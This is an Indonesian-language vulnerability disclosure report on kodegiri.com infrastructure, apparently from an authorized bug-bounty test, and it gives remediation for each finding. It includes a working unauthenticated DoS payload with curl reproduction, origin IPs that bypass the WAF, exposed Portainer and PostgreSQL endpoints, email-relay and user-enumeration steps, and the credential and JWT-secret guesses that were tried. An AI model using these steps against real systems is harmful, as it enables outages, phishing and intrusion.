# Laporan Kerentanan - Infrastruktur kodegiri.com

- Target: `kodegiri.com` dan subdomain terkait (ami, management, crm, project, hiring, sso)
- Tanggal pengujian: 12 Desember 2026
- Tester: authorized bug bounty / red team (sesuai scope program yang berlaku)
- Metode: black-box (recon pasif + aktif), read-only kecuali uji DoS terbatas untuk verifikasi dampak
- Deliverable: laporan ini + folder `poc_screenshots/` (8 file PNG)

---

## 1. Ringkasan Eksekutif

Ditemukan satu kerentanan yang sudah **terbukti penuh** (unauthenticated Denial of Service pada API AMI) dan beberapa **kesalahan konfigurasi infrastruktur berisiko tinggi** yang terbuka langsung ke internet:

1. API `ami.kodegiri.com` bisa dijatuhkan tanpa autentikasi dengan satu request (proses Node crash, seluruh `/api/*` mati beberapa detik, lalu auto-restart; bisa diulang untuk outage berkelanjutan).
2. Panel manajemen Docker **Portainer Business Edition 2.45.4** terbuka langsung di IP origin (`:9000`), melewati Cloudflare, dan versinya ketinggalan (security release 2.45.5 memperbaiki beberapa advisory Critical/High).
3. **PostgreSQL** (kandidat database auth/SSO) terbuka ke internet di port `5432`.
4. `project.kodegiri.com` menjalankan **PLANKA 2.1.1** yang persis rentan terhadap path traversal `GHSA-8jqr-gh78-qjp7` (fixed 2.2.1); eksekusi penuh butuh akun.

Catatan kejujuran (penting untuk triage): RCE/ATO penuh pada Portainer dan PLANKA **belum** dieksekusi karena butuh kredensial/akun yang tidak tersedia. Yang dibuktikan adalah eksposur, versi rentan, dan DoS. Jangan menuliskan "Critical 9.1 gabungan" — CVSS tidak dijumlahkan, dan 9.1 milik advisory tertentu (dengan precondition), bukan skor keseluruhan engagement.

---

## 2. Tabel Severity & Status Validasi

| # | Temuan | Severity | CVSS | Status |
|---|--------|----------|------|--------|
| 1 | Unauthenticated DoS `/api/auth/login` (AMI) | High | 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H) | **Terbukti penuh** (reproduksi curl + Python) |
| 2 | Portainer BE 2.45.4 terekspos internet + advisory Critical (fixed 2.45.5) | High (eksposur) / Critical (potensi RCE bila kredensial didapat) | 9.1 = CVSS4 GHSA-8567 (punya precondition, bukan status instance ini) | Eksposur + versi terverifikasi; RCE belum dieksekusi (butuh kredensial) |
| 3 | PostgreSQL auth/SSO terbuka ke internet (`:5432`) | High | ~6.5–7.5 (network-reachable DB) | Terverifikasi reachable + MD5 auth; breach butuh password |
| 4 | PLANKA 2.1.1 path traversal | Medium (severity advisory) → High impact (arbitrary file read) | (advisory tanpa CVSS) | Komponen rentan terverifikasi; eksekusi butuh akun |
| 5 | Stack trace / internal path disclosure (AMI) | Low | ~3.7 | Terbukti |
| 6 | Unauthenticated Email Relay / branded spoofing (`/api/walkthrough`) | Medium | ~5.3–6.5 | **Terbukti penuh** (email diterima di inbox uji) |
| 7 | User enumeration via password reset (CRM) | Medium | ~5.3 (CWE-204) | **Terbukti penuh** (200 vs 422) |
| 8 | Server-side expression evaluation (walkthrough `name`) | Low | — | Terkonfirmasi (`{{7*7}}`->49) tapi evaluator terbatas, tanpa RCE |
| 9 | CORS misconfig: reflect any origin (+`null`) & credentials, semua method (CRM) | Medium / High (dengan same-site XSS) | ~6.5 | **Terbukti** |
| 10 | Tidak ada rate limiting (CRM login + reset, AMI walkthrough) | Low/Medium | ~5.3 (CWE-307) | **Terbukti** |
| 11 | Clickjacking pada AMI (tanpa XFO/CSP; token di localStorage) | Medium | ~4.3-5.4 (CWE-1021) | **Terbukti** (framable) |
| 12 | DMARC `p=none` (email spoofing possible) | Low | ~3.1 | Terbukti (DNS) |
| 13 | Missing HSTS (CRM/AMI/PLANKA) | Low | ~3.1 | Terbukti |

---

## 3. TEMUAN 1 (HIGH) - Unauthenticated Denial of Service via Object Injection

- Endpoint: `POST https://ami.kodegiri.com/api/auth/login`
- CVSS 3.1: **7.5 High** (`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`)
- CWE: CWE-400 (Uncontrolled Resource Consumption), CWE-248 (Uncaught Exception)

### Akar masalah
Handler login tidak memvalidasi tipe. Saat field `email` dikirim sebagai object JSON (bukan string), terjadi uncaught error pada proses Node.js sehingga proses mati. Reverse proxy lalu mengembalikan 404/502 untuk semua rute API sampai proses auto-restart.

### Langkah reproduksi (PowerShell-safe; simpan body ke file agar quote tidak rusak)
Simpan payload ke `p.json`:
```json
{"email":{"$ne":null},"password":"x"}
```
Baseline:
```
curl.exe -s -o NUL -w "config=%{http_code}\n" https://ami.kodegiri.com/api/config
# config=200
curl.exe -s -o NUL -w "login=%{http_code}\n" -X POST https://ami.kodegiri.com/api/auth/login -H "Content-Type: application/json" --data-binary "{\"email\":\"\",\"password\":\"\"}"
# login=400
```
Trigger crash:
```
curl.exe -s -o NUL -w "crash=%{http_code}\n" -X POST https://ami.kodegiri.com/api/auth/login -H "Content-Type: application/json" --data-binary "@p.json"
# crash=502
```
Sesaat setelahnya seluruh API down (polling):
```
curl.exe -s -o NUL -w "config=%{http_code}\n" https://ami.kodegiri.com/api/config
# config=404
curl.exe -s -o NUL -w "login=%{http_code}\n" -X POST https://ami.kodegiri.com/api/auth/login -H "Content-Type: application/json" --data-binary "{\"email\":\"\",\"password\":\"\"}"
# login=404
```
Hasil polling terukur (Python urllib, independen dari curl):
```
BASELINE /api/config: 200
BASELINE login: 400
crash payload -> 502
t+1s  config=404  login=404
t+2s  config=404  login=404
t+3s  config=404  login=404
t+4s  config=200  login=400   <- recovered
```
Reproducible 3x. Payload dengan `email` sebagai string (termasuk `' OR '1'='1`) TIDAK crash dan balas 401 generik, jadi bukan SQLi — murni masalah tipe object.

### Dampak
Penyerang tanpa autentikasi dapat menjatuhkan seluruh API AMI (auth, chatbot, dashboard) berulang kali. Satu request ≈ beberapa detik downtime (terukur 3–5 detik); request berulang = outage berkelanjutan (availability).

### Rekomendasi
- Validasi tipe: `typeof req.body.email === 'string'`, `typeof req.body.password === 'string'`, selain itu 400.
- try/catch di handler async + middleware error + `process.on('unhandledRejection')`.
- Rate limit endpoint login sudah ada (15 menit/IP) dan tidak bisa di-bypass via `X-Forwarded-For`/`X-Real-IP`; crash tetap terjadi karena validasi tipe + error handling belum benar.
- Healthcheck/auto-restart yang lebih cepat + alerting.

---

## 4. TEMUAN 2 (HIGH / CRITICAL RISK) - Portainer Business Edition 2.45.4 Terekspos Internet

- Target: `http://103.129.148.218:9000` (IP origin ami.kodegiri.com, tidak melewati Cloudflare)
- Verifikasi versi: `GET /api/system/status` → `{"Version":"2.45.4", ...}`
- Admin sudah terinisialisasi: `GET /api/users/admin/check` → `204`
- `GET /api/settings/public` → `AuthenticationMethod:1`, `RequiresSetupToken:false`

### Advisory yang relevan (ada di 2.45.4, fixed di 2.45.5, rilis 9 Des 2026)
- `GHSA-4hp9-chvp-3rxc` (CRITICAL, CWE-94): user standar -> eksekusi kode sebagai root di server Portainer via Compose `provider`.
- `GHSA-pr27-8822-32hh` (CRITICAL): `returnUrl` -> admin takeover (butuh user standar + admin klik link).
- `GHSA-8567-mhj7-v28r` (CRITICAL, CVSS4 9.1): impersonasi Edge endpoint tanpa login ketika stored Edge ID blank (butuh environment Edge dengan ID blank; di instance ini `EnableEdgeComputeFeatures:false`, jadi precondition belum dikonfirmasi).
- `GHSA-26fw-3r96-m725` (HIGH): alias `/browse` -> baca/tulis file host sebagai root (butuh user standar + environment via agent).

Catatan: ini advisory **GHSA** (GitHub Security Advisory); pada data yang dibaca belum ada CVE ID terassign. Hindari menulis "CVE" tanpa nomor.

### Langkah reproduksi
```
curl.exe -s http://103.129.148.218:9000/api/system/status
# {"Version":"2.45.4","InstanceID":"e803957a-5d4d-45be-a90e-7195e9240631"}
curl.exe -s -o NUL -w "%{http_code}\n" http://103.129.148.218:9000/api/users/admin/check
# 204
curl.exe -s http://103.129.148.218:9000/api/settings/public
# {"AuthenticationMethod":1, ... "RequiresSetupToken":false, "EnableEdgeComputeFeatures":false ...}
```
Uji pengamanan (tidak berhasil takeover lewat init): `POST /api/users/admin/init` → `409 {"message":"Unable to create administrator user","details":"An administrator user already exists"}`.

### Dampak
Panel orkestrasi Docker terbuka ke internet dan melewati WAF. Bila kredensial diperoleh (brute force/credential reuse/bocor), penyerang dapat menjalankan container, membaca env/secret (JWT secret, DB, API key), dan RCE host. Status saat ini: **eksposur + versi rentan** (belum ada kredensial, jadi RCE belum dieksekusi).

### Rekomendasi
- Upgrade Portainer ke **2.45.5** (atau 3.2.0 untuk line 3.x).
- Tutup port `9000` dari internet; akses hanya via VPN/jump host.
- Batasi IP origin agar hanya menerima koneksi dari IP Cloudflare (cegah bypass).

---

## 5. TEMUAN 3 (HIGH) - PostgreSQL Terbuka ke Internet

- Target: `139.59.244.26:5432` (host origin yang juga melayani management/project/hiring)
- Port scan (dari internet): `22, 80, 443, 5432` OPEN.

### Langkah reproduksi (handshake, bukan eksploitasi)
1. Buka TCP ke `139.59.244.26:5432`.
2. Kirim SSLRequest (`00 00 00 08 04 d2 16 2f`) → server balas `N` (tidak pakai SSL, tapi PostgreSQL aktif).
3. Kirim StartupMessage `user=postgres database=postgres` → server balas `R` dengan auth type `5` (AuthenticationMD5Password) + salt acak.
4. Kirim respons MD5 dengan password tebakan → server balas:
   `FATAL: password authentication failed for user "postgres"` (SQLSTATE 28P01).

Contoh output yang terekam:
```
SSLRequest -> b'N'
Startup(user=postgres) -> Authentication request type 5 (MD5). Raw: b'R\x00\x00\x00\x0c\x00\x00\x00\x05...'
Kirim password 'postgres' -> FATAL: password authentication failed for user "postgres"
```
Default credentials (`postgres/postgres`, `postgres/password`, `admin/admin`, `sso/sso`, dll) gagal → belum breach.

### Dampak
Database autentikasi/SSO terbuka ke publik. Memungkinkan brute force / credential stuffing; bila password lemah atau bocor → dump user/session → ATO massal. (Saat ini belum terbukti breach.)

### Rekomendasi
- Tutup `5432` dari internet (firewall/security group), whitelist IP aplikasi.
- Rotasi kredensial DB, audit log akses, pertimbangkan scram-sha-256.
- Pastikan host origin tidak dapat diakses langsung (hanya via Cloudflare).

---

## 6. TEMUAN 4 (MEDIUM advisory / HIGH impact) - PLANKA 2.1.1 Path Traversal

- Target: `https://project.kodegiri.com`
- Versi: `GET /api/bootstrap` → `{"item":{...,"version":"2.1.1"}}`
- Advisory: `GHSA-8jqr-gh78-qjp7` (severity advisory: medium) — *Path traversal in JWT-protected static file routes allows authenticated arbitrary file read*. Vulnerable range `2.1.1`, fixed `2.2.1`.

### Akar masalah (dari source PLANKA 2.1.1)
Route `GET /user-avatars/*`, `/background-images/*`, `/favicons/*` memverifikasi cookie `accessToken` (signature JWT), lalu:
`path.join(uploadsBasePath, 'protected/user-avatars', <path dari req.url>)` — tanpa memastikan hasil tetap di dalam uploads root. Dengan `../` (pakai `curl --path-as-is`) user terautentikasi dapat membaca file arbitrer yang bisa dibaca proses PLANKA (termasuk `.env`/config yang memuat `SECRET_KEY` dan kredensial DB).

### Langkah reproduksi (status saat ini: butuh akun)
```
curl.exe -s https://project.kodegiri.com/api/bootstrap
# {"item":{...,"version":"2.1.1"}}
curl.exe -s -o NUL -w "%{http_code}\n" https://project.kodegiri.com/user-avatars/test.png
# 401  (tanpa token)
```
Catatan: kami sudah mencoba forge JWT dengan secret contoh PLANKA (`notsecretkey`, `changeme`, `planka`, dll) → semua `401`, jadi `SECRET_KEY` instance ini bukan default. Eksekusi penuh (arbitrary file read) membutuhkan satu akun PLANKA valid. Bukti saat ini: **komponen versi rentan terkonfirmasi**.

### Dampak
Dengan akun apa pun, penyerang bisa membaca file internal (`.env`, config) → bocor `SECRET_KEY`/kredensial DB → eskalasi ke full compromise.

### Rekomendasi
- Upgrade PLANKA ke `>= 2.2.1` (disarankan 2.3.1).
- Pastikan `SECRET_KEY` kuat & unik (deteksi nilai contoh `notsecretkey`).
- Batasi akses ke instance.

---

## 7. TEMUAN 5 (LOW) - Stack Trace / Internal Path Disclosure

- Endpoint: `POST https://ami.kodegiri.com/api/walkthrough` **dan** `POST https://ami.kodegiri.com/api/auth/login`
- Trigger: kirim body JSON tidak valid (misalnya missing quotes) dengan `Content-Type: application/json`.
- Respons: stack trace lengkap, contoh:
```
SyntaxError: Expected property name or '}' in JSON at position 1
    at parse (/app/node_modules/pdf-parse/dist/pdf-parse/cjs/index.cjs:1:44741)
    at parse (/app/node_modules/body-parser/lib/types/json.js:96:19)
    ...
```
Membocorkan path internal (`/app/node_modules/...`) dan detail runtime. Dampak langsung rendah, tapi memudahkan pemetaan. Rekomendasi: matikan stack trace di production, kembalikan error JSON generik.

---

## 7A. TEMUAN 6 (MEDIUM) - Unauthenticated Email Relay / Branded Spoofing (`/api/walkthrough`)

- Endpoint: `POST https://ami.kodegiri.com/api/walkthrough`
- Severity: Medium (~CVSS 5.3–6.5); CWE-284/CWE-20 (penyalahgunaan pengiriman email tanpa autentikasi)
- Status: **Terbukti penuh**

### Akar masalah
Endpoint publik menerima `name/email/company/industry/priority/message` lalu mengirim email **dari `no-reply@kodegiri.com`** (via Brevo) ke **alamat email yang dikirim penyerang**, dengan subject/isi yang dipengaruhi input. Tidak ada autentikasi/rate limit.

### Langkah reproduksi
1. Siapkan inbox uji (contoh: mailbox via API mail.tm).
2. Kirim (tanpa login):
```json
POST /api/walkthrough
{"name":"QA Relay","email":"<inbox_penyerang>","company":"QA Victim Corp","industry":"IT","priority":"Security","message":"relay proof"}
```
3. Respons: `HTTP 200 {"ok":true,"messageId":"<...@kodegiri.com>"}`.
4. Dalam <10 detik, inbox menerima email:
```
From:    no-reply@kodegiri.com  (AMI Neo by Kodegiri)
To:      <inbox_penyerang>
Subject: AMI Neo Executive Walkthrough Request Received (QA Victim Corp)

Hi QA Relay,
Thank you for requesting an AMI Neo executive walkthrough for QA Victim Corp (IT - Security)...
```

### Dampak
Penyerang tanpa login dapat mengirim email resmi ber-brand Kodegiri ke **korban mana pun** (phishing/social engineering) dari domain `kodegiri.com` (SPF/DKIM aligned lewat Brevo), serta membanjiri inbox/menghabiskan kuota Brevo. Isi HTML body meng-escape `name/company` (bukan HTML injection), tetapi primitif "branded sender abuse" tetap berbahaya.
Catatan: endpoint menerima pengiriman berulang tanpa 429/CSRF yang teramati.

### Rekomendasi
- Tambahkan CAPTCHA/rate limit + verifikasi (double opt-in) pada form walkthrough.
- Jangan kirim email konfirmasi ke alamat yang dikendalikan penyerang tanpa verifikasi.
- Pantau kuota/reputasi Brevo.

---

## 7B. TEMUAN 7 (MEDIUM) - User Enumeration via Password Reset (crm.kodegiri.com)

- Endpoint: `POST https://crm.kodegiri.com/password/email`
- Severity: Medium (~CVSS 5.3, CWE-204 Observable Response Discrepancy)
- Status: **Terbukti penuh**

### Akar masalah
Endpooint forgot-password membedakan respons untuk email terdaftar vs tidak:
- terdaftar → `HTTP 200 {"message":"We have emailed your password reset link!"}`
- tidak terdaftar → `HTTP 422 {"message":"We can't find a user with that email address."}`
Tidak ada rate limit teramati.

### Langkah reproduksi
1. Ambil CSRF: `GET /sanctum/csrf-cookie` (simpan cookie `XSRF-TOKEN`).
2. POST (form-encoded) dengan header `X-XSRF-TOKEN: <token ter-decode>`:
```
POST https://crm.kodegiri.com/password/email
Content-Type: application/x-www-form-urlencoded

email=admin@kodegiri.com
=> HTTP 200  {"message":"We have emailed your password reset link!"}     <-- AKUN VALID

email=nonexistentqczz9h@example.com
=> HTTP 422  {"message":"We can't find a user with that email address."} <-- TIDAK ADA
```
3. Burst 8 request cepat → semua `422`, tidak ada `429` (tidak ada rate limit).

### Dampak
Penyerang dapat meng-enumerasi akun karyawan/admin (contoh terkonfirmasi: `admin@kodegiri.com`), lalu memakai daftar tersebut untuk phishing, credential stuffing, atau membanjiri inbox user valid dengan reset email (mail abuse).

### Rekomendasi
- Selalu balas pesan generik yang sama untuk email valid/tidak valid (cegah enumeration).
- Tambahkan rate limit + CAPTCHA pada reset password.
- Pantau percobaan reset massal.

---

## 7C. TEMUAN 8 (LOW) - Server-Side Expression Evaluation pada field `name` (`/api/walkthrough`)

- Endpoint: `POST https://ami.kodegiri.com/api/walkthrough`
- Severity: Low
- Status: Terkonfirmasi, tetapi evaluator terbatas (tidak ada RCE).

### Fakta
Field `name` dievaluasi sebagai ekspresi di server: `name="{{7*7}}"` menghasilkan email berisi `Hi 49,`; `name="{{100+3}}"` -> `Hi 103,`; `name="{{(2^10)+sqrt(9)}}"` -> `Hi 1024.000000,`. Namun evaluator **menolak** method/properti/string/constructor (`{{ 'abc'.toUpperCase() }}`, `{{ pi.constructor... }}`, `{{ require(...) }}`, `{{ this.process... }}` semua error/kosong), dan `{{ pi }}`/`{{ process.version }}` kosong. Jadi ini **math expression evaluator terbatas**, bukan template engine penuh -> RCE tidak tercapai. Nilai report di sini hanya sebagai catatan (bisa dipakai untuk CPU DoS via ekspresi berat, tapi kelasnya availability yang sudah tercakup Temuan 1).

### Rekomendasi
Jangan evaluasi input user sebagai ekspresi; kirim sebagai string biasa (escape) di template email.

---

## 7D. TEMUAN 9 (MEDIUM / HIGH) - CORS Misconfiguration pada CRM (crm.kodegiri.com)

- Endpoint: seluruh API CRM (`https://crm.kodegiri.com/api/*`, `/sanctum/csrf-cookie`)
- Severity: Medium; **High** bila dikombinasikan dengan XSS/subdomain takeover di `*.kodegiri.com`
- CWE: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)

### Bukti
```
GET https://crm.kodegiri.com/api/contacts
Origin: https://evil9x7q.example
-> HTTP 302
   Access-Control-Allow-Origin: https://evil9x7q.example
   Access-Control-Allow-Credentials: true

GET /api/user   Origin: null
-> access-control-allow-origin: null
   access-control-allow-credentials: true

OPTIONS /api/contacts   Origin: https://evil9x7q.example
Access-Control-Request-Method: DELETE
-> access-control-allow-origin: https://evil9x7q.example
   access-control-allow-credentials: true
   access-control-allow-methods: DELETE   (GET/POST/PUT/PATCH/DELETE semua direfleksikan)
```

### Dampak & batasan (jujur)
Server merefleksikan **Origin apa pun** (termasuk `null`) + `Allow-Credentials: true` + semua method. Cookie session `kodegiri_crm_session` memakai `SameSite=Lax`, sehingga fetch lintas-site murni dari `evil.example` tidak membawa cookie (mitigasi utama). Namun:
- `Origin: null` diterima (sandboxed iframe).
- Semua `*.kodegiri.com` dianggap **same-site** oleh browser, jadi XSS di subdomain mana pun (atau subdomain takeover) akan **mengirim cookie** ke `crm.kodegiri.com` dan CORS mengizinkan penyerang **membaca + menulis** data CRM (contacts, deals, users) -> potensi **ATO/data breach**. Ini latent High.

### Rekomendasi
Ganti CORS menjadi allowlist origin spesifik (mis. hanya `https://crm.kodegiri.com`), jangan refleksikan Origin, jangan izinkan `null`, dan jangan set `Allow-Credentials: true` untuk origin arbitrer.

---

## 7E. TEMUAN 10 (LOW/MEDIUM) - Tidak Ada Rate Limiting (CRM login/reset, AMI walkthrough)

- CWE-307 (Improper Restriction of Excessive Authentication Attempts)

### Bukti
- CRM `POST /login`: 20 percobaan beruntun (password salah) -> 20x `422`, **0x 429**.
- CRM `POST /password/email`: 8 percobaan cepat -> 8x `422`, **0x 429**.
- AMI `POST /api/walkthrough`: 4 request cepat -> 4x `200`, **0x 429** (email relay tanpa batas).
- Catatan: AMI `/api/auth/login` **punya** rate limit (15 menit/IP); bypass `X-Forwarded-For`/`X-Real-IP`/`X-Client-IP` gagal, jadi tidak termasuk.

### Dampak
- CRM: brute force/credential stuffing pada login (tanpa lockout), plus reset-email bombing ke user valid (dikombinasikan dengan Temuan 7 enumeration).
- AMI walkthrough: pengiriman email ber-brand Kodegiri tanpa batas ke alamat arbitrer (phishing/spam, kuota Brevo).

### Rekomendasi
Rate limit + CAPTCHA + lockout progresif pada login dan reset; limit keras pada form walkthrough.

---

## 7F. TEMUAN 11 (MEDIUM) - Clickjacking pada AMI (ami.kodegiri.com)

- Endpoint: halaman `ami.kodegiri.com` (`/`, `/login`, `/dashboard`)
- CWE-1021 (Improper Restriction of Rendered UI Layers / Clickjacking)

### Bukti
```
GET https://ami.kodegiri.com/login
-> X-Frame-Options: (TIDAK ADA)
-> Content-Security-Policy: (TIDAK ADA / tidak ada frame-ancestors)
-> Strict-Transport-Security: (TIDAK ADA)
```
Halaman berhasil di-embed di iframe dari origin penyerang (lihat `poc_screenshots/09_clickjacking.png`).

### Dampak
AMI menyimpan token auth di **localStorage** (bukan cookie), sehingga untuk user yang sudah login, halaman di dalam iframe **tetap terautentikasi** (SameSite tidak berlaku). Penyerang bisa melakukan **blind clickjacking**: overlay UI agar user menekan aksi sensitif (kirim chat, buat/hapus agent, ubah knowledge base/company, dsb). Khusus akun superadmin, dampaknya lebih besar (manajemen user/company).

### Rekomendasi
Kirim `Content-Security-Policy: frame-ancestors 'self'` dan/atau `X-Frame-Options: SAMEORIGIN` di semua halaman.

---

## 7G. TEMUAN 12 & 13 (LOW) - DMARC `p=none` dan Missing HSTS

- **DMARC tidak enforcing**: `_dmarc.kodegiri.com` = `v=DMARC1; p=none; rua=mailto:rua@dmarc.brevo.com`. SPF `~all`. DKIM Brevo aktif (`brevo1/brevo2._domainkey`). Dengan `p=none`, email spoofing `From: *@kodegiri.com` tidak ditolak/quarantine (hanya dilaporkan) -> mempermudah phishing, terutama dikombinasikan dengan Temuan 6 (email relay).
- **HSTS hilang** di `crm.kodegiri.com`, `ami.kodegiri.com`, `project.kodegiri.com` (tidak ada `Strict-Transport-Security`), sedangkan `management`/`hiring` punya. Risiko downgrade/MitM terbatas (Low).

Rekomendasi: naikkan DMARC ke `p=quarantine`/`reject` setelah monitoring; tambahkan HSTS.

---

## 8. Catatan Recon Pendukung

- Subdomain live: `www`, `ami`, `crm`, `management`, `hiring`, `project`, `sso`.
- `ami.kodegiri.com` → origin `103.129.148.218` (bukan Cloudflare). `sso.kodegiri.com` → `139.59.244.26` (bukan Cloudflare) yang juga origin untuk management/project/hiring.
- Karena origin bisa diakses langsung via IP + Host header, proteksi/WAF Cloudflare bisa dilewati (relevan untuk semua temuan di atas).
- `sso.kodegiri.com` (Go) mengembalikan `404 page not found` untuk semua path termasuk `/oidc/auth`; tombol "Login by Kodegiri SSO" di management mengarah ke endpoint tsb → login SSO tampak rusak dari internet (availability). Perlu konfirmasi apakah SSO memang internal-only.
- WordPress, CRM (Innoclapps), management (Laravel), hiring (VRMS) terlihat di-harden (dotfiles 403, REST sensitif 401); belum ditemukan bug di sana.

---

## 9. Bukti / PoC Screenshot (`poc_screenshots/`)

- `01_ami_dos.png` — baseline 200/400 → payload object → 502 → poll 404 → pulih.
- `02_portainer.png` — system/status 2.45.4, admin/check 204, settings/public, mapping advisory.
- `03_postgres.png` — handshake PostgreSQL (SSLRequest=N, auth type 5=MD5, FATAL auth failed) + port scan.
- `04_planka.png` — /api/bootstrap 2.1.1 + route tanpa token 401 + advisory GHSA-8jqr.
- `05_email_relay.png` — email relay: request tanpa auth + email benar-benar diterima dari no-reply@kodegiri.com.
- `06_crm_enum.png` — user enumeration: admin@kodegiri.com = 200, random = 422, burst tanpa 429.
- `07_crm_cors.png` — CORS reflect any origin (+null) + credentials + semua method.
- `08_ratelimit.png` — bukti tidak ada rate limit (CRM login/reset, AMI walkthrough) + catatan AMI login punya limit.
- `09_clickjacking.png` — halaman AMI berhasil di-embed di iframe penyerang (tanpa XFO/CSP).
- `live_portainer_ui.png`, `live_portainer_status.png`, `live_planka_bootstrap.png`, `live_planka_401.png` — screenshot browser live.
- Sumber HTML evidence: `poc_screenshots/poc_1_ami_dos.html` dst.

---

## 10. Dampak Gabungan (ringkas)

1. **Availability:** API AMI dapat dijatuhkan tanpa autentikasi, berulang.
2. **Potensi Host Takeover (RCE):** Portainer terekspos + versi rentan; butuh kredensial untuk dieksekusi.
3. **Potensi Database/ATO Breach:** PostgreSQL auth/SSO terbuka; butuh password untuk breach.
4. **Potensi Data Exfiltration:** PLANKA path traversal; butuh akun.

---

## 11. Rekomendasi Prioritas

1. **Segera:** tutup `9000` (Portainer) dan `5432` (PostgreSQL) dari internet; upgrade Portainer ke 2.45.5.
2. **Segera:** perbaiki validasi tipe + error handling + rate limit di API AMI (stop DoS).
3. **Tinggi:** upgrade PLANKA ke >= 2.2.1; rotasi `SECRET_KEY` bila masih nilai contoh.
4. **Tinggi:** batasi origin IP hanya menerima trafik dari Cloudflare (cegah bypass WAF).
5. **Sedang:** matikan stack trace di production; rotasi kredensial DB; aktifkan monitoring/alert pada crash API.

---

## 12. Catatan Metode & Hygiene

- Pengujian terbatas pada aset in-scope. Tidak ada eksfiltrasi data atau manipulasi data produksi.
- Uji DoS dilakukan seminimal mungkin untuk membuktikan dampak; service pulih otomatis dan dicek kembali up (AMI `/api/config` = 200, Portainer up).
- Kredensial default hanya dicoba dalam jumlah kecil (bukan brute force masif) dan tidak berhasil.

---

## 13. Lampiran: Percobaan Eskalasi (hasil negatif, agar tidak dianggap berhenti prematur)

Dilakukan untuk mengejar CRITICAL (RCE/ATO), semuanya belum berhasil:
- **AMI**: NoSQLi objek -> crash (DoS, bukan bypass); SQLi string (error/time-based) -> tidak injectable; header trust (`X-User-Id`/`X-Role`/`X-Forwarded-User`) -> 401; JWT `alg:none` -> ditolak; demo JWT -> ditolak; login rate-limit/objek -> crash. Firebase Auth/Storage/Firestore anon -> 404/locked.
- **AMI SSTI/expression**: `{{7*7}}`->49 tapi evaluator math-only; `constructor`/`process`/`require`/`this`/string/method -> error/kosong (bukan RCE).
- **Email relay**: body HTML meng-escape `name/company/industry/priority` -> bukan HTML injection; email header injection ditolak validasi email.
- **PLANKA 2.1.1**: forge JWT dengan ~19 secret umum (notsecretkey, changeme, planka, dll) -> 401; secret bukan default; tidak ada registrasi; `/api/_internal/config` & `/attachments/.../download` -> 401; `/swagger.json` 404; static traversal butuh token.
- **Portainer 2.45.4**: `/api/users/admin/check`=204 (admin ada); `/api/users/admin/init`->409 (tidak bisa takeover); kredensial admin umum -> 422; route Edge (`/api/edge/*`) -> 404 (Edge compute disabled); `GHSA-8567` butuh environment Edge dengan EdgeID blank (tidak ada). Hanya eksposur + versi rentan yang terbukti.
- **PostgreSQL 139.59.244.26:5432**: MD5 auth; ~100 kombinasi user/password umum & company-themed -> gagal. Eksposur valid, breach belum.
- **WordPress**: `wp-json/wp/v2/users` 403 (CF), form-submissions/abilities/code-snippets/ai1wm/mcp -> 401; oEmbed proxy -> 401; `.env`/`.git`/backup -> 403/404; plugin versi baru (LiteSpeed 7.9.5, Code Snippets 4.2.0, AIO 7.114, Elementor 4.4.3).
- **Subdomain takeover**: crt.sh/hackertarget/DoH -> semua dead subdomain = NXDOMAIN, tanpa CNAME dangling -> tidak ada takeover.
- **Laravel origin**: `.env`/`.git`/`bootstrap/cache/config.php`/`config/*.php` -> 403/404; `APP_DEBUG` tidak bocor.
- **SSO**: `sso.kodegiri.com` (Go) 404 untuk semua path termasuk `/oidc/auth` (login SSO management tampak rusak/availability); `admin-sso` NXDOMAIN.

Kesimpulan: satu-satunya temuan yang **exploitable tanpa kredensial** dengan dampak High adalah DoS AMI (Temuan 1). Item Critical (Portainer RCE, PLANKA file-read) valid secara versi/eksposur tetapi **butuh kredensial/akun** yang tidak tersedia saat pengujian.

### Putaran tambahan (uji negatif)
- DOM XSS via URL param (`?token=`, `?login=`, `?redirect=`, `?error=`) di AMI/CRM -> tidak direfleksikan (dicek pakai Chrome `--dump-dom`).
- Host-based SSRF/routing ke Portainer/Postgres via `Host: 127.0.0.1:9000` dll di Go proxy (139.59.244.26) dan origin AMI -> semua 404; tidak ada route internal.
- Header reflection / cache poisoning (`X-Forwarded-Host`, `X-Forwarded-Proto`, `X-Original-URL`) di WP/AMI/CRM -> tidak direfleksikan.
- Open redirect (`?redirect=`, `?next=`, `?url=`) di WP -> tidak ada.
- SSRF via field tambahan `/api/walkthrough` (`website/url/logo/webhook` ke webhook.site) -> tidak ada fetch.
- Enum media WordPress (178 item) -> hanya gambar + 3 PDF company profile (tidak ada backup/.env/SQL).
- PLANKA weak-credential test terbatas -> dihentikan: burst dibalas **403** (kemungkinan rate-limit Cloudflare/PLANKA), single request balik 401 normal; tidak ada kredensial lemah yang ditemukan.
- AMI login timing enumeration -> **tidak konsisten** (run1 +51ms, run2 -18ms) => noise, tidak dilaporkan.
- CRM OAuth social login -> tidak dikonfigurasi (`google.client_id` kosong), route OAuth hanya untuk calendar/mail (butuh auth).
